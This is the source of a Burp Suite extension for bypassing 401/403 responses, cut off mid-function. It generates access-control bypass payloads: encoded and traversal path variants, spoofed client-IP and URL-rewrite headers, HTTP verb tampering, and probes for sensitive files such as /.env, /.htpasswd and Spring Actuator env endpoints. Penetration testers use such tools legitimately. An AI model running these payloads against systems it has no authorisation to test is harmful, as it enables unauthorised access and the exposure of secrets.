# -*- coding: utf-8 -*-
# 401/403 Bypass Extension v1.8.
# Author: Shantanu Saxena | Coded with DeepSeek.
# Agartha 403 corpus credit: Volkan Dindar (https://github.com/volkandindar/agartha).
# Baseline-first, proxy-selection driven, rate-limited, possible-bypass only.
from __future__ import print_function

from burp import (IBurpExtender, ITab, IContextMenuFactory,
                  IMessageEditorController, IExtensionStateListener)
from javax.swing import (
    JPanel, JScrollPane, JTable, JButton, JSplitPane, JMenuItem,
    JFileChooser, SwingUtilities, JTabbedPane, JLabel, JTextField,
    JCheckBox, JComboBox, RowFilter, JOptionPane, JProgressBar, JToolBar, Box,
    ListSelectionModel, BorderFactory
)
from javax.swing.table import DefaultTableModel, TableRowSorter
from javax.swing.event import ListSelectionListener, DocumentListener
from java.awt import (BorderLayout, FlowLayout, Dimension,
                      GridBagLayout, GridBagConstraints, Insets)
from java.util import ArrayList
from java.lang import Runnable, Thread
import jarray
import json
import time
import datetime
import traceback
import hashlib
import re
from urlparse import urlsplit

DEBUG = False

try:
    text_type = unicode
except NameError:
    text_type = str


class Log(object):
    @staticmethod
    def log(category, function, level, message):
        try:
            if DEBUG:
                print('[%s] [%s] [%s] [%s] %s' % (
                    time.strftime('%Y-%m-%d %H:%M:%S'), category,
                    function, level, str(message)))
        except Exception:
            pass


# ---------------------------------------------------------------------------
# Check definitions (ported from the Node harness)
# ---------------------------------------------------------------------------

VERSION = '1.8'
AUTHOR = 'Shantanu Saxena'
CREDITS = 'Coded with DeepSeek'
AGARTHA_CREDIT = 'Agartha 403 corpus inspired by Volkan Dindar (https://github.com/volkandindar/agartha)'
TOOL_NAME = '401/403 Bypass Extension'

DEFAULT_VERBS = ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'HEAD',
                 'OPTIONS', 'TRACE', 'INVENTED', 'ABC', 'CONNECT', 'DEBUG']
VERSION_CANDIDATES = [0, 1, 2, 3, 4]
VERSION_LABELS = ['beta', 'internal', 'latest']
CLIENT_IP = '127.0.0.1'

FRAMEWORK_PROBES = [
    ("actuator", "Actuator root", "/actuator"),
    ("actuator", "Actuator health", "/actuator/health"),
    ("actuator", "Actuator info", "/actuator/info"),
    ("actuator", "Actuator env", "/actuator/env"),
    ("actuator", "Actuator beans", "/actuator/beans"),
    ("actuator", "Actuator mappings", "/actuator/mappings"),
    ("actuator", "Actuator configprops", "/actuator/configprops"),
    ("actuator", "Actuator threaddump", "/actuator/threaddump"),
    ("actuator", "Actuator loggers", "/actuator/loggers"),
    ("actuator", "Actuator metrics", "/actuator/metrics"),
    ("actuator", "Actuator prometheus", "/actuator/prometheus"),
    ("actuator", "Actuator jolokia", "/actuator/jolokia"),
    ("actuator", "Actuator gateway routes", "/actuator/gateway/routes"),
    ("actuator", "Actuator hystrix stream", "/actuator/hystrix.stream"),
    ("actuator", "Actuator auditevents", "/actuator/auditevents"),
    ("actuator", "Actuator caches", "/actuator/caches"),
    ("actuator", "Actuator conditions", "/actuator/conditions"),
    ("actuator", "Actuator scheduled tasks", "/actuator/scheduledtasks"),
    ("actuator", "Actuator startup", "/actuator/startup"),
    ("actuator", "Actuator shutdown", "/actuator/shutdown"),
    ("actuator", "Actuator refresh", "/actuator/refresh"),
    ("actuator-bypass", "Actuator trailing slash", "/actuator/"),
    ("actuator-bypass", "Actuator double slash", "//actuator"),
    ("actuator-bypass", "Actuator leading semicolon", "/;/actuator"),
    ("actuator-bypass", "Actuator leading dot-semicolon", "/.;/actuator"),
    ("actuator-bypass", "Actuator encoded dot", "/%2e/actuator"),
    ("actuator-bypass", "Actuator double-encoded dot", "/%252e/actuator"),
    ("actuator-bypass", "Actuator Unicode slash", "/%ef%bc%8factuator"),
    ("actuator-bypass", "Actuator semicolon css", "/actuator;.css"),
    ("actuator-bypass", "Actuator semicolon js", "/actuator;.js"),
    ("actuator-bypass", "Actuator dot json", "/actuator.json"),
    ("actuator-bypass", "Actuator Tomcat traversal", "/actuator/..;/"),
    ("actuator-bypass", "Actuator uppercase", "/ACTUATOR"),
    ("actuator-bypass", "Actuator encoded slash", "/actuator%2f"),
    ("actuator-alt", "Manage health", "/manage/health"),
    ("actuator-alt", "Management health", "/management/health"),
    ("actuator-alt", "Env", "/env"),
    ("actuator-alt", "Jolokia", "/jolokia"),
    ("actuator-alt", "Gateway routes", "/gateway/routes"),
    ("actuator-alt", "Hystrix stream", "/hystrix.stream"),
    ("api-docs", "Swagger UI", "/swagger-ui.html"),
    ("api-docs", "Swagger UI index", "/swagger-ui/index.html"),
    ("api-docs", "Swagger v2", "/v2/api-docs"),
    ("api-docs", "Swagger v3", "/v3/api-docs"),
    ("api-docs", "OpenAPI", "/openapi.json"),
    ("debug", "Django debug toolbar", "/__debug__/"),
    ("debug", "Django debug toolbar alt", "/_debug_toolbar/"),
    ("debug", "Laravel .env", "/.env"),
    ("debug", "Laravel Telescope", "/telescope"),
    ("debug", "ASP.NET ELMAH", "/elmah.axd"),
    ("debug", "ASP.NET trace", "/trace.axd"),
    ("tomcat", "Tomcat manager", "/manager/html"),
    ("tomcat", "Tomcat manager status", "/manager/status"),
    ("tomcat", "Tomcat host manager", "/host-manager/html"),
    ("tomcat", "Tomcat examples", "/examples/"),
    ("tomcat", "Tomcat WEB-INF", "/WEB-INF/web.xml"),
    ("tomcat", "JBoss JMX console", "/jmx-console/"),
    ("tomcat", "JBoss invoker", "/invoker/JMXInvokerServlet"),
    ("weblogic", "WebLogic console", "/console"),
    ("weblogic", "WebLogic WLS-WSAT", "/wls-wsat/CoordinatorPortType"),
    ("weblogic", "WebLogic domain runtime", "/management/weblogic/latest/domainRuntime"),
    ("iis", "IIS web.config", "/web.config"),
    ("iis", "IIS Web.config", "/Web.config"),
    ("iis", "IIS App_Data", "/App_Data/"),
    ("iis", "IIS FrontPage", "/_vti_bin/"),
    ("iis", "IIS trace ADS", "/trace.axd::$DATA"),
    ("iis", "IIS ELMAH space", "/elmah.axd%20"),
    ("apache", "Apache server-status", "/server-status"),
    ("apache", "Apache server-info", "/server-info"),
    ("apache", "Apache .htaccess", "/.htaccess"),
    ("apache", "Apache .htpasswd", "/.htpasswd"),
    ("nginx", "Nginx stub status", "/nginx_status"),
    ("laravel", "Laravel Ignition health", "/_ignition/health-check"),
    ("laravel", "Laravel Ignition execute", "/_ignition/execute-solution"),
    ("laravel", "Laravel log", "/storage/logs/laravel.log"),
    ("symfony", "Symfony profiler", "/_profiler"),
    ("symfony", "Symfony web debug", "/_wdt"),
    ("symfony", "Symfony dev front controller", "/app_dev.php"),
    ("django", "Django admin", "/admin/"),
    ("django", "Django admin login", "/admin/login/"),
    ("rails", "Rails info", "/rails/info"),
    ("rails", "Rails properties", "/rails/info/properties"),
    ("rails", "Rails routes", "/rails/info/routes"),
    ("jenkins", "Jenkins script", "/script"),
    ("jenkins", "Jenkins manage", "/manage"),
    ("jenkins", "Jenkins CLI", "/cli"),
    ("jenkins", "Jenkins async people", "/asynchPeople/"),
    ("kubernetes", "Kubernetes API", "/api"),
    ("kubernetes", "Kubernetes APIs", "/apis"),
    ("kubernetes", "Kubernetes healthz", "/healthz"),
    ("kubernetes", "Kubernetes metrics", "/metrics"),
    ("kubernetes", "Kubernetes OpenAPI", "/openapi/v2"),
    ("docker", "Docker version", "/version"),
    ("docker", "Docker info", "/info"),
    ("docker", "Docker containers", "/containers/json"),
    ("prometheus", "Prometheus healthy", "/-/healthy"),
    ("prometheus", "Prometheus ready", "/-/ready"),
    ("prometheus", "Prometheus targets", "/api/v1/targets"),
    ("prometheus", "Prometheus config", "/api/v1/status/config"),
    ("grafana", "Grafana health", "/api/health"),
    ("grafana", "Grafana user", "/api/user"),
    ("consul", "Consul leader", "/v1/status/leader"),
    ("consul", "Consul services", "/v1/catalog/services"),
    ("consul", "Consul UI", "/ui/"),
    ("etcd", "etcd version", "/version"),
    ("etcd", "etcd health", "/health"),
    ("etcd", "etcd v2 keys", "/v2/keys"),
    ("solr", "Solr admin", "/solr/"),
    ("solr", "Solr cores", "/solr/admin/cores"),
    ("elasticsearch", "Elasticsearch indices", "/_cat/indices"),
    ("elasticsearch", "Elasticsearch cluster health", "/_cluster/health"),
    ("elasticsearch", "Elasticsearch nodes", "/_nodes"),
    ("kibana", "Kibana status", "/api/status"),
    ("kibana", "Kibana app", "/app/kibana"),
    ("rabbitmq", "RabbitMQ overview", "/api/overview"),
    ("rabbitmq", "RabbitMQ queues", "/api/queues"),
]


def as_text(value):
    if value is None:
        return ''
    if isinstance(value, text_type):
        return value
    try:
        return value.decode('utf-8')
    except Exception:
        return str(value)


def byte_value(ch):
    return ch if isinstance(ch, int) else ord(ch)


def pct_bytes(value):
    if isinstance(value, text_type):
        value = value.encode('utf-8')
    return ''.join('%%%02x' % byte_value(ch) for ch in value)


def pct_first_byte(value):
    if not value:
        return value
    raw = value.encode('utf-8') if isinstance(value, text_type) else value
    first = raw[0] if len(raw) else ''
    return ('%%%02x' % byte_value(first)) + value[1:]


def double_pct_first_byte(value):
    if not value:
        return value
    raw = value.encode('utf-8') if isinstance(value, text_type) else value
    first = raw[0] if len(raw) else ''
    return ('%%25%02x' % byte_value(first)) + value[1:]


def join_path(parent, segment):
    return '%s/%s' % (parent, segment)


def split_path_ctx(path):
    path = path or '/'
    clean = path if len(path) <= 1 else path.rstrip('/')
    parts = clean.split('/')
    indexes = [i for i, part in enumerate(parts) if part != '']
    if not indexes:
        return {
            'clean': clean, 'parts': parts, 'last': -1, 'previous': None,
            'parent': '', 'last_segment': '', 'previous_segment': '',
            'depth': 0,
        }
    last = indexes[-1]
    previous = indexes[-2] if len(indexes) > 1 else None
    return {
        'clean': clean,
        'parts': parts,
        'last': last,
        'previous': previous,
        'parent': '/'.join(parts[:last]) or '',
        'last_segment': parts[last],
        'previous_segment': parts[previous] if previous is not None else parts[last],
        'depth': len(indexes),
    }


def path_ctx_parts(ctx):
    return list(ctx['parts'])


# -- original three path payloads -------------------------------------------

def build_path_attempts(target):
    ctx = split_path_ctx(target['path'])
    attempts = []
    parts = path_ctx_parts(ctx)

    if ctx['last'] < 0:
        return [
            {
                'group': 'special', 'id': 'special:path-param',
                'name': 'Path parameter',
                'url': url_with_path(target, '/;x=1'),
                'method': target['method'], 'headers': {},
            },
            {
                'group': 'special', 'id': 'special:suffix-param',
                'name': 'Suffix parameter',
                'url': url_with_path(target, '/;actuator'),
                'method': target['method'], 'headers': {},
            },
            {
                'group': 'special', 'id': 'special:encoded-char',
                'name': 'Encoded character', 'url': target['url'],
                'method': target['method'], 'headers': {},
            },
        ]

    # ;x=1 before the final segment
    variant = list(parts)
    if ctx['previous'] is None:
        variant.insert(ctx['last'], ';x=1')
    else:
        variant[ctx['previous']] = variant[ctx['previous']] + ';x=1'
    attempts.append({
        'group': 'special', 'id': 'special:path-param', 'name': 'Path parameter',
        'url': url_with_path(target, '/'.join(variant)),
        'method': target['method'], 'headers': {},
    })

    # ;actuator suffix
    variant = list(parts)
    variant[ctx['last']] = variant[ctx['last']] + ';actuator'
    attempts.append({
        'group': 'special', 'id': 'special:suffix-param', 'name': 'Suffix parameter',
        'url': url_with_path(target, '/'.join(variant)),
        'method': target['method'], 'headers': {},
    })

    # encoded first byte of final segment
    variant = list(parts)
    variant[ctx['last']] = pct_first_byte(variant[ctx['last']])
    attempts.append({
        'group': 'special', 'id': 'special:encoded-char', 'name': 'Encoded character',
        'url': url_with_path(target, '/'.join(variant)),
        'method': target['method'], 'headers': {},
    })
    return attempts


# -- path normalization -----------------------------------------------------

def build_normalization_attempts(target):
    ctx = split_path_ctx(target['path'])
    clean = ctx['clean']
    parent = ctx['parent']
    last = ctx['last_segment']
    previous = ctx['previous_segment']
    depth = ctx['depth']

    rules = [
        ('double-slash', 'Double slash', join_path(parent, '/' + last)),
        ('leading-double-slash', 'Leading double slash', '/' + clean),
        ('dot-segment', 'Dot segment', join_path(parent, './' + last)),
        ('leading-dot-segment', 'Leading dot segment', '/%2e' + clean),
        ('leading-double-encoded-dot-segment', 'Leading double-encoded dot segment', '/%252e' + clean),
        ('double-encoded-dotdot-segment', 'Double-encoded dot-dot segment', '/%252e%252e/' + clean.lstrip('/')),
        ('leading-encoded-slash', 'Leading encoded slash', '/%2f' + clean.lstrip('/')),
        ('leading-double-encoded-slash', 'Leading double-encoded slash', '/%252f' + clean.lstrip('/')),
        ('overlong-slash', 'Overlong UTF-8 slash', '/%c0%af' + clean.lstrip('/')),
        ('overlong-slash-2', 'Overlong UTF-8 slash (E0)', '/%e0%80%af' + clean.lstrip('/')),
        ('unicode-slash', 'Unicode slash', '/%ef%bc%8f' + clean.lstrip('/')),
        ('encoded-dot-segment', 'Encoded dot segment', join_path(parent, '%2e/' + last)),
        ('double-encoded-dot-segment', 'Double-encoded dot segment', join_path(parent, '%252e/' + last)),
        ('dotdot-segment', 'Dot-dot segment', join_path(parent, '../%s/%s' % (previous, last))),
        ('encoded-dotdot-segment', 'Encoded dot-dot segment', join_path(parent, '%%2e%%2e/%s/%s' % (previous, last))),
        ('dotdot-encoded-slash', 'Dot-dot with encoded slash', join_path(parent, '..%%2f%s/%s' % (previous, last))),
        ('encoded-slash', 'Encoded slash', '%s%%2f%s' % (parent, last)),
        ('double-encoded-slash', 'Double-encoded slash', '%s%%252f%s' % (parent, last)),
        ('encoded-backslash', 'Encoded backslash', '%s%%5c%s' % (parent, last)),
        ('tomcat-semicolon', 'Tomcat ..;/', join_path(parent, '../;/%s' % last)),
        ('semicolon-css', 'Semicolon .css', clean + ';.css'),
        ('semicolon-js', 'Semicolon .js', clean + ';.js'),
        ('semicolon-slash', 'Semicolon slash', clean + ';/'),
        ('leading-semicolon', 'Leading semicolon', '/;' + clean),
        ('leading-dot-semicolon', 'Leading dot-semicolon', '/.;' + clean),
        ('encoded-semicolon', 'Encoded semicolon', clean + '%3b'),
        ('matrix-empty', 'Empty matrix parameter', clean + ';'),
        ('path-param-encoded', 'Encoded path parameter', '%s%%3bx=1/%s' % (parent, last)),
        ('trailing-slash', 'Trailing slash', clean + '/'),
        ('trailing-slash-dot', 'Trailing slash dot', clean + '/.'),
        ('leading-dot-tail', 'Leading dot and trailing dot-dot', '/./' + clean.lstrip('/') + '/..'),
        ('trailing-double-slash', 'Trailing double slash', clean + '//'),
        ('trailing-json', 'Trailing .json', clean + '.json'),
        ('trailing-dot', 'Trailing dot', clean + '.'),
        ('null-byte', 'Null byte', clean + '%00'),
        ('null-byte-newline', 'Null-byte newline', clean + '..%0a'),
        ('null-byte-cr', 'Null-byte carriage return', clean + '..%0d'),
        ('null-byte-tab', 'Null-byte tab', clean + '..%09'),
        ('null-byte-01', 'Null-byte 01', clean + '..%01'),
        ('case-upper', 'Uppercase path', clean.upper()),
        ('full-encoded-last-segment', 'Fully encoded final segment', '%s/%s' % (parent, pct_bytes(last))),
        ('double-encoded-first-byte', 'Double-encoded first byte', '%s/%s' % (parent, double_pct_first_byte(last))),
    ]

    return [{
        'group': 'normalization', 'id': 'normalization:' + rule_id,
        'name': name, 'url': url_with_path(target, path),
        'method': target['method'], 'headers': {},
    } for rule_id, name, path in rules]


# -- API version downgrade --------------------------------------------------

def build_version_attempts(target):
    parts = target['path'].split('/')
    attempts = []
    seen = set()
    for index, part in enumerate(parts):
        match = re.match(r'^v(\d+)$', part, re.I)
        if not match:
            continue
        original = int(match.group(1))
        for version in VERSION_CANDIDATES:
            if version == original:
                continue
            candidate = list(parts)
            candidate[index] = 'v%d' % version
            path = '/'.join(candidate)
            url = url_with_path(target, path)
            if url in seen:
                continue
            seen.add(url)
            attempts.append({
                'group': 'version', 'id': 'version:v%d' % version,
                'name': 'API version v%d' % version, 'url': url,
                'method': target['method'], 'headers': {},
            })
        for label in VERSION_LABELS:
            candidate = list(parts)
            candidate[index] = label
            path = '/'.join(candidate)
            url = url_with_path(target, path)
            if url in seen:
                continue
            seen.add(url)
            attempts.append({
                'group': 'version', 'id': 'version:%s' % label,
                'name': 'API version %s' % label, 'url': url,
                'method': target['method'], 'headers': {},
            })
    return attempts


# -- framework-specific path tricks -----------------------------------------

def build_framework_path_attempts(target):
    ctx = split_path_ctx(target['path'])
    clean = ctx['clean']
    parent = ctx['parent']
    last = ctx['last_segment']
    depth = ctx['depth']

    rules = [
        ('tomcat-jsessionid', 'Tomcat ;jsessionid', clean + ';jsessionid=1'),
        ('tomcat-jsessionid-traversal', 'Tomcat ;jsessionid traversal', clean + ';jsessionid=..;/'),
        ('iis-ads', 'IIS ::$DATA', clean + '::$DATA'),
        ('iis-shortname', 'IIS short name', clean + '~1'),
        ('iis-trailing-space', 'IIS trailing space', clean + '%20'),
        ('iis-trailing-encoded-dot', 'IIS trailing encoded dot', clean + '%2e'),
        ('iis-encoded-backslash', 'IIS encoded backslashes', '/' + clean.lstrip('/').replace('/', '%5c')),
        ('nginx-off-by-slash', 'Nginx off-by-slash', '%s..%s' % (parent, last)),
        ('spring-actuator-traversal', 'Spring Actuator traversal',
         '%s/%sactuator' % (clean, '../' * depth)),
        ('spring-actuator-tomcat-traversal', 'Spring Actuator Tomcat traversal',
         '%s/%sactuator' % (clean, '..;/' * depth)),
        ('spring-actuator-encoded-traversal', 'Spring Actuator encoded traversal',
         '%s/%sactuator' % (clean, '%2e%2e/' * depth)),
    ]

    return [{
        'group': 'framework-path', 'id': 'framework-path:' + rule_id,
        'name': name, 'url': url_with_path(target, path),
        'method': target['method'], 'headers': {},
    } for rule_id, name, path in rules]


# -- header checks ----------------------------------------------------------

def build_segment_attempts(target):
    parts = target['path'].split('/')
    attempts = []

    for index, segment in enumerate(parts):
        if not segment:
            continue

        upper_parts = list(parts)
        upper_parts[index] = segment.upper()
        if upper_parts[index] != segment:
            attempts.append({
                'group': 'segment', 'id': 'segment:upper:%d' % index,
                'name': 'Uppercase segment %d' % (index + 1),
                'url': url_with_path(target, '/'.join(upper_parts)),
                'method': target['method'], 'headers': {},
            })

        encoded_segment = None
        for position, character in enumerate(segment):
            if character.isalnum():
                raw = character.encode('utf-8') if isinstance(character, text_type) else character
                encoded_segment = (segment[:position] +
                                   ''.join('%%%02x' % byte_value(byte) for byte in raw) +
                                   segment[position + 1:])
                break

        if encoded_segment is not None:
            encoded_parts = list(parts)
            encoded_parts[index] = encoded_segment
            attempts.append({
                'group': 'segment', 'id': 'segment:encode:%d' % index,
                'name': 'Encode character in segment %d' % (index + 1),
                'url': url_with_path(target, '/'.join(encoded_parts)),
                'method': target['method'], 'headers': {},
            })

    return attempts


# Agartha 403 corpus — inspired by and adapted from Agartha by Volkan Dindar
# (https://github.com/volkandindar/agartha).
def build_agartha_attempts(target):
    ctx = split_path_ctx(target['path'])
    path = ctx['clean']
    parts = ctx['parts']
    indexes = [index for index, part in enumerate(parts) if part != '']
    attempts = []
    seen = set()

    def add(rule_id, name, path_value):
        if path_value == path:
            return
        url = url_with_path(target, path_value)
        if url in seen:
            return
        seen.add(url)
        attempts.append({
            'group': 'agartha', 'id': 'agartha:' + rule_id,
            'name': name, 'url': url,
            'method': target['method'], 'headers': {},
        })

    boundary_markers = [
        '/%2e%2e/', '/../', '/..././', '/..;/', '/..;', '..;',
        '/./', '/;/', '//;//', '/.;/', '/;', '/.;', '/%2e/',
        '/%2f/', '/%20/', '/%3b/', '/%00/', '/%ff/', '/%01/',
        '/%0a/', '/%0d/', '/%09/',
    ]
    suffix_markers = [
        '.', './', '../', '/../', '/./', '/.', '/..', '..', '..;/',
        '.;/', '/..;', '/.;', '/..;/', '/.;/', '%09', '%09/', '/..%09',
        '..%09', '/.%09', '.%09', '%00', '%00/', '/..%00', '..%00',
        '/.%00', '.%00', '%ff', '%ff/', '/..%ff', '..%ff', '/.%ff',
        '.%ff', '%01', '%01/', '/..%01', '..%01', '/.%01', '.%01',
        '%20', '%20/', '/..%20', '..%20', '/.%20', '.%20', '%0a',
        '%0a/', '/..%0a', '..%0a', '/.%0a', '.%0a', '%0d', '%0d/',
        '/..%0d', '..%0d', '/.%0d', '.%0d', '/*', '*', '%2f',
    ]
    file_extensions = [
        '.js', ';.js', '.html', ';.html', '.js%2f', ';.js%2f',
        '.html%2f', ';.html%2f', ';index.html', '%00.html',
        ';%00.html', '%00.js', ';%00.js',
    ]
    slash_multipliers = ['//', '///', '////', '/////']

    for index in indexes[1:]:
        prefix = '/'.join(parts[:index])
        suffix = '/'.join(parts[index:])
        for marker in boundary_markers:
            add('boundary:%d:%s' % (index, marker),
                'Boundary insert %s' % marker, prefix + marker + suffix)

    for suffix in suffix_markers:
        add('suffix:%s' % suffix, 'Path suffix %s' % suffix, path + suffix)

    for extension in file_extensions:
        add('extension:%s' % extension, 'File extension %s' % extension,
            path + extension)

    for multiplier in slash_multipliers:
        add('slashes:%s' % multiplier, 'Slash multiplier %s' % multiplier,
            path.replace('/', multiplier))

    for index in indexes[1:]:
        prefix = '/'.join(parts[:index])
        suffix = '/'.join(parts[index:])
        add('case:upper:%d' % index, 'Uppercase from segment %d' % index,
            prefix + '/' + suffix.upper())
        add('case:lower:%d' % index, 'Lowercase from segment %d' % index,
            prefix + '/' + suffix.lower())

    if path.endswith('/'):
        add('trailing:remove', 'Remove trailing slash', path[:-1] or '/')
    else:
        add('trailing:add', 'Add trailing slash', path + '/')

    add('null:prefix', 'Null-byte prefix', '/%00' + path)
    for suffix in ['%00', '/../%00', '%00/../', '/..%00/', '/%00/..']:
        add('null:combo:%s' % suffix, 'Null traversal %s' % suffix, path + suffix)

    # Agartha also appends some markers after the query string.
    for suffix in ['.', '../', '/../', '%00', '%09', '%20', '..;/', '/..;/']:
        url = target['url'] + suffix
        if url in seen:
            continue
        seen.add(url)
        attempts.append({
            'group': 'agartha', 'id': 'agartha:after-query:%s' % suffix,
            'name': 'After-query suffix %s' % suffix, 'url': url,
            'method': target['method'], 'headers': {},
        })
    return attempts


def build_header_attempts(target):
    path_value = target['path'] + (('?' + target['query']) if target['query'] else '')
    root = target['origin'] + '/'
    bundle = {
        'x-forwarded-for': CLIENT_IP,
        'x-real-ip': CLIENT_IP,
        'x-client-ip': CLIENT_IP,
        'x-originating-ip': CLIENT_IP,
        'x-forwarded-host': 'localhost',
        'x-forwarded-proto': 'https',
        'x-original-url': path_value,
        'x-rewrite-url': path_value,
    }
    rules = [
        ('x-original-url', 'X-Original-URL (original URL)', {'x-original-url': path_value}, None, None),
        ('x-original-url-root', 'X-Original-URL (root URL)', {'x-original-url': path_value}, root, None),
        ('x-rewrite-url', 'X-Rewrite-URL (original URL)', {'x-rewrite-url': path_value}, None, None),
        ('x-rewrite-url-root', 'X-Rewrite-URL (root URL)', {'x-rewrite-url': path_value}, root, None),
        ('x-forwarded-for', 'X-Forwarded-For', {'x-forwarded-for': CLIENT_IP}, None, None),
        ('x-forwarded-for-localhost', 'X-Forwarded-For localhost', {'x-forwarded-for': 'localhost'}, None, None),
        ('forwarded-for', 'Forwarded-For', {'forwarded-for': CLIENT_IP}, None, None),
        ('x-remote-ip', 'X-Remote-IP', {'x-remote-ip': CLIENT_IP}, None, None),
        ('client-ip', 'Client-IP', {'client-ip': CLIENT_IP}, None, None),
        ('cluster-client-ip', 'Cluster-Client-IP', {'cluster-client-ip': CLIENT_IP}, None, None),
        ('x-real-ip', 'X-Real-IP', {'x-real-ip': CLIENT_IP}, None, None),
        ('x-client-ip', 'X-Client-IP', {'x-client-ip': CLIENT_IP}, None, None),
        ('x-originating-ip', 'X-Originating-IP', {'x-originating-ip': CLIENT_IP}, None, None),
        ('x-custom-ip-authorization', 'X-Custom-IP-Authorization', {'x-custom-ip-authorization': CLIENT_IP}, None, None),
        ('true-client-ip', 'True-Client-IP', {'true-client-ip': CLIENT_IP}, None, None),
        ('x-forwarded', 'X-Forwarded', {'x-forwarded': CLIENT_IP}, None, None),
        ('x-remote-addr', 'X-Remote-Addr', {'x-remote-addr': CLIENT_IP}, None, None),
        ('x-proxyuser-ip', 'X-ProxyUser-Ip', {'x-proxyuser-ip': CLIENT_IP}, None, None),
        ('cf-connecting-ip', 'CF-Connecting-IP', {'cf-connecting-ip': CLIENT_IP}, None, None),
        ('fastly-client-ip', 'Fastly-Client-IP', {'fastly-client-ip': CLIENT_IP}, None, None),
        ('x-cluster-client-ip', 'X-Cluster-Client-IP', {'x-cluster-client-ip': CLIENT_IP}, None, None),
        ('x-original-remote-addr', 'X-Original-Remote-Addr', {'x-original-remote-addr': CLIENT_IP}, None, None),
        ('x-forwarded-server', 'X-Forwarded-Server', {'x-forwarded-server': 'localhost'}, None, None),
        ('x-forward-for', 'X-Forward-For', {'x-forward-for': CLIENT_IP}, None, None),
        ('x-trusted-ip', 'X-Trusted-IP', {'x-trusted-ip': CLIENT_IP}, None, None),
        ('x-requested-by', 'X-Requested-By', {'x-requested-by': CLIENT_IP}, None, None),
        ('x-requested-for', 'X-Requested-For', {'x-requested-for': CLIENT_IP}, None, None),
        ('via', 'Via', {'via': '127.0.0.1'}, None, None),
        ('x-forwarded-for-10-0-0-0', 'X-Forwarded-For 10.0.0.0',
         {'x-forwarded-for': '10.0.0.0'}, None, None),
        ('x-forwarded-for-10-0-0-1', 'X-Forwarded-For 10.0.0.1',
         {'x-forwarded-for': '10.0.0.1'}, None, None),
        ('x-forwarded-for-172-16-0-0', 'X-Forwarded-For 172.16.0.0',
         {'x-forwarded-for': '172.16.0.0'}, None, None),
        ('x-forwarded-for-port-443', 'X-Forwarded-For 127.0.0.1:443',
         {'x-forwarded-for': '127.0.0.1:443'}, None, None),
        ('x-forwarded-for-port-80', 'X-Forwarded-For 127.0.0.1:80',
         {'x-forwarded-for': '127.0.0.1:80'}, None, None),
        ('x-forwarded-for-ipv6', 'X-Forwarded-For ::1',
         {'x-forwarded-for': '::1'}, None, None),
        ('content-type-json', 'Content-Type application/json',
         {'content-type': 'application/json'}, None, None),
        ('content-type-form', 'Content-Type x-www-form-urlencoded',
         {'content-type': 'application/x-www-form-urlencoded'}, None, None),
        ('content-type-text', 'Content-Type text/plain',
         {'content-type': 'text/plain'}, None, None),
        ('content-type-xml', 'Content-Type application/xml',
         {'content-type': 'application/xml'}, None, None),
        ('x-override-url', 'X-Override-URL', {'x-override-url': path_value}, None, None),
        ('x-override-url-root', 'X-Override-URL root', {'x-override-url': path_value}, root, None),
        ('x-http-destinationurl', 'X-Http-Destinationurl', {'x-http-destinationurl': path_value}, None, None),
        ('x-http-destinationurl-root', 'X-Http-Destinationurl root', {'x-http-destinationurl': path_value}, root, None),
        ('x-proxy-url', 'X-Proxy-Url', {'x-proxy-url': path_value}, None, None),
        ('x-proxy-url-root', 'X-Proxy-Url root', {'x-proxy-url': path_value}, root, None),
        ('x-original-host', 'X-Original-Host', {'x-original-host': 'localhost'}, None, None),
        ('x-forwarded-for-chain', 'X-Forwarded-For chain', {'x-forwarded-for': CLIENT_IP + ', ' + CLIENT_IP}, None, None),
        ('x-forwarded-proto', 'X-Forwarded-Proto', {'x-forwarded-proto': 'https'}, None, None),
        ('x-forwarded-port', 'X-Forwarded-Port', {'x-forwarded-port': '443'}, None, None),
        ('x-forwarded-host', 'X-Forwarded-Host', {'x-forwarded-host': 'localhost'}, None, None),
        ('x-host', 'X-Host', {'x-host': 'localhost'}, None, None),
        ('x-forwarded-prefix', 'X-Forwarded-Prefix', {'x-forwarded-prefix': '/'}, None, None),
        ('forwarded', 'Forwarded', {'forwarded': 'for=%s;proto=https;host=localhost' % CLIENT_IP}, None, None),
        ('host-localhost', 'Host localhost', {'host': 'localhost'}, None, None),
        ('host-loopback', 'Host loopback', {'host': CLIENT_IP}, None, None),
        ('host-admin', 'Host admin', {'host': 'admin'}, None, None),
        ('user-agent-googlebot', 'User-Agent Googlebot',
         {'user-agent': 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'}, None, None),
        ('user-agent-curl', 'User-Agent curl', {'user-agent': 'curl/8.0'}, None, None),
        ('x-http-method-override', 'X-HTTP-Method-Override', {'x-http-method-override': 'GET'}, None, None),
        ('x-method-override', 'X-Method-Override', {'x-method-override': 'GET'}, None, None),
        ('x-http-method-override-post', 'POST + X-HTTP-Method-Override',
         {'x-http-method-override': 'GET'}, None, 'POST'),
        ('x-method-override-post', 'POST + X-Method-Override',
         {'x-method-override': 'GET'}, None, 'POST'),
        ('trusted-header-bundle', 'Trusted header bundle', bundle, None, None),
    ]

    attempts = []
    for rule_id, name, headers, url, method in rules:
        attempts.append({
            'group': 'header', 'id': 'header:' + rule_id, 'name': name,
            'url': url or target['url'], 'method': method or target['method'],
            'headers': headers,
        })

    agartha_url_value = 'http://localhost' + path_value
    agartha_ip_headers = [
        'x-originating-ip', 'x-forwarded-for', 'x-forwarded', 'x-remote-ip',
        'x-remote-addr', 'x-proxyuser-ip', 'x-client-ip', 'true-client-ip',
        'cluster-client-ip', 'x-custom-ip-authorization', 'x-forward-for',
        'x-real-ip', 'x-host', 'x-forwarded-host', 'x-trusted-ip',
        'x-forwarded-server',
    ]
    for header_name in agartha_ip_headers:
        attempts.append({
            'group': 'header',
            'id': 'header:agartha-url-value:' + header_name,
            'name': '%s = localhost URL' % header_name,
            'url': target['url'],
            'method': target['method'],
            'headers': {header_name: agartha_url_value},
        })

    attempts.append({
        'group': 'header', 'id': 'header:host-remove',
        'name': 'Remove Host header', 'url': target['url'],
        'method': target['method'], 'headers': {}, 'remove_headers': ['host'],
    })
    return attempts


# -- verb checks ------------------------------------------------------------

def build_verb_attempts(target):
    attempts = []
    for verb in DEFAULT_VERBS:
        if verb == target['method']:
            continue
        attempt = {
            'group': 'verb', 'id': 'verb:' + verb.lower(),
            'name': '%s method' % verb, 'url': target['url'],
            'method': verb, 'headers': {},
        }
        if verb == 'HEAD':
            attempt['body'] = ''
        attempts.append(attempt)
    return attempts


def build_auth_attempts(target):
    attempts = []

    def add(rule_id, name, headers=None, remove_headers=None, url=None):
        attempts.append({
